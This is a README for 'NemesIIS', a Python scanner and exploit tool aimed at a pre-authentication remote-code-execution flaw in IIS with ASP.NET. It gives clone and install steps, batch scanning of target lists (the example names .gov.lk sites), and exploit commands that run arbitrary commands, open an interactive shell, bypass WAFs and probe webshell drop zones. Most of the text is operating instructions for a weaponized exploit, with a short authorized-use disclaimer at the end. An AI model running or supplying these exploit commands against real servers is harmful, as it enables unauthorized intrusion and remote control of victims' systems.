# NemesIIS — CVE-2026-142748

**Pre-Auth RCE Scanner & Exploit Tool for IIS + ASP.NET Framework**

> Developed by **xgh0st** · MATH LAB  
> For authorized security assessments only

---

## About

**CVE-2026-142748 (NemesIIS)** is a critical pre-authentication remote code execution vulnerability in Microsoft IIS combined with classic ASP.NET on .NET Framework. An unauthenticated attacker can send a specially crafted URL that IIS routes through the WinSxS component store, causing ASP.NET to compile and execute attacker-controlled VB.NET code.

- **CVSS:** 9.8 Critical  
- **EPSS:** 0.99 (top 1% exploitation probability)  
- **CISA KEV:** Yes — actively exploited in the wild  
- **Wormable:** Yes — no credentials required  
- **Patch:** December 8, 2026 .NET Framework Security Update  

This tool covers the full assessment workflow — passive detection through active exploitation — in a single script.

---

## Features

| Mode | What it does |
|---|---|
| **Detection** | Passive IIS/ASP.NET fingerprinting (T1–T9), patch probe, WinSxS traversal probe |
| **Batch scan** | Multi-threaded scan of a URL list with CSV/JSON/HTML report output |
| **Exploit check** | Confirms RCE via VB.NET X-Marker injection (no user command) |
| **Command exec** | Runs arbitrary commands on the target via `WScript.Shell` |
| **Interactive shell** | Persistent command shell on exploitable targets |
| **WAF bypass** | Case-alternation, backslash, and combo path variants to bypass WAF rules |
| **Scan cache** | Caches detection results locally — exploit mode skips re-scanning |

---

## Requirements

```
Python 3.8+
requests
urllib3
```

Install dependencies:

```bash
pip install requests urllib3
```

---

## Installation

```bash
git clone https://github.com/0xMadhusankha/nemesiis-poc-CVE-2026-142748.git
cd nemesiis-poc-CVE-2026-142748
pip install requests urllib3
python nemesiis.py --help
```

---

## Usage

### Scan a single target

```bash
python nemesiis.py -t https://target.example.com
```

### Scan a list of targets

```bash
python nemesiis.py -f targets.txt
```

`targets.txt` — one URL per line, `#` for comments:

```
https://example.gov.lk
another.gov.lk
# this line is ignored
```

### Save reports

```bash
python nemesiis.py -f targets.txt -H report.html -o report.csv -j report.json
```

---

## Exploit Mode

> **AUTHORISED USE ONLY. Written permission required for every target.**

### Confirm RCE (no command run)

```bash
python nemesiis.py -t https://target.example.com --exploit
```

### Run a command

```bash
python nemesiis.py -t https://target.example.com --exploit --cmd "whoami /all"
python nemesiis.py -t https://target.example.com --exploit --cmd "systeminfo"
python nemesiis.py -t https://target.example.com --exploit --cmd "ipconfig /all"
```

### Interactive shell

```bash
python nemesiis.py -t https://target.example.com --exploit --shell
```

Shell aliases available inside the session:

| Alias | Expands to |
|---|---|
| `sysinfo` | `systeminfo` |
| `users` | `net user` |
| `procs` | `tasklist /v` |
| `netcons` | `netstat -ano` |
| `privs` | `whoami /priv` |
| `groups` | `whoami /groups` |

### WAF bypass

```bash
python nemesiis.py -t https://target.example.com --exploit --shell --waf-bypass
```

### Fast mode (top 6 components only)

```bash
python nemesiis.py -t https://target.example.com --exploit --fast
```

### Filter by architecture

```bash
python nemesiis.py -t https://target.example.com --exploit --arch amd64
```

### Use through a proxy (Burp Suite etc.)

```bash
python nemesiis.py -t https://target.example.com --exploit --shell --proxy http://127.0.0.1:8080
```

---

## Scan Cache

Detection results are cached in `.nemesiis_cache.json` (TTL: 24 hours). When you run `--exploit` or `--shell` on a previously scanned target, the detection phase is skipped instantly.

```bash
# Force fresh scan
python nemesiis.py -t https://target.example.com --no-cache --exploit

# Change cache TTL to 1 hour
python nemesiis.py -t https://target.example.com --cache-ttl 1 --exploit

# Clear all cached results
python nemesiis.py --clear-cache -t dummy
```

---

## All Options

```
Target:
  -t, --target URL       Single target URL
  -f, --file URLS.TXT    File with target URLs (one per line)

Scan tuning:
  --threads N            Parallel threads (default: 10)
  --timeout SEC          Request timeout in seconds (default: 12)
  --retries N            Retries per URL (default: 2)
  --no-deep              Skip aspnet_client / error-page / .axd probes
  --no-patch-probe       Skip T7 patch probe
  --no-winsxs-probe      Skip T10 WinSxS traversal probe
  --winsxs-file FILE     Custom WinSxS component list (overrides built-in)

Exploit:
  -e, --exploit          Confirm RCE via VB.NET header marker
  --cmd COMMAND          Run command on exploitable target
  --shell                Interactive shell on exploitable target
  --waf-bypass           Try WAF bypass path variants
  --arch x86|amd64|arm64|all   Filter WinSxS component list by CPU arch
  --fast                 Top 6 components only (faster)
  --exploit-mode header|body   Output mode (default: header)
  --proxy URL            Proxy for exploit requests

Cache:
  --no-cache             Ignore cache, force fresh scan
  --cache-ttl HOURS      Cache TTL in hours (default: 24)
  --clear-cache          Delete cache file and exit

Output:
  -o, --csv FILE.CSV     CSV report
  -j, --json FILE.JSON   JSON report
  -H, --html FILE.HTML   HTML report
  --high-only            Show only HIGH/COMPROMISED results
  --no-color             Disable ANSI colours
```

---

## Detection Techniques

| ID | Technique |
|---|---|
| T1 | HTTP response headers (Server, X-Powered-By, X-AspNet-Version) |
| T2 | Cookie name inspection (ASP.NET_SessionId, .ASPXAUTH) |
| T3 | Response body scan (__VIEWSTATE, NEMESIIS-RCE marker) |
| T4 | /aspnet_client/ probe — CLR version + webshell drop zone |
| T5 | Error-page version extraction |
| T6 | ScriptResource/WebResource.axd handler probe |
| T7 | Patch probe — `/(X(A))/<260s>+U+2028+rand.aspx` |
| T8 | Exact build classification vs. MSRC fixed builds |
| T9 | Webshell drop zone scan (/App_Start/, /Config/) |
| T10 | WinSxS traversal probe — 25 priority + 31 extended components |

---

## Patch Status

| Result | Meaning |
|---|---|
| `PATCHED` | HTTP 400 ≤16 bytes — IIS-level rejection confirmed |
| `UNPATCHED` | Build < MSRC fixed build — not patched |
| `WAF BLOCKED` | WAF intercepted probe — does **not** mean patched |
| `NOT DETECTED` | Server processed exploit-shaped path |

---

## Related CVEs

Apply all three updates:

| CVE | Description |
|---|---|
| CVE-2026-142748 | NemesIIS — Dec 8 .NET Framework security update |
| CVE-2026-145705 | iis2bleed — machineKey leak; Dec cumulative update |
| CVE-2026-105519 | IIS Forms Auth bypass — separate out-of-band update |

---

## Disclaimer

This tool is for **authorized security testing only**. Use it only on systems you own or have written authorization to test. Unauthorized use against any system is illegal. The developer and MATH LAB accept no liability for misuse.

---

*MATH LAB · xgh0st*
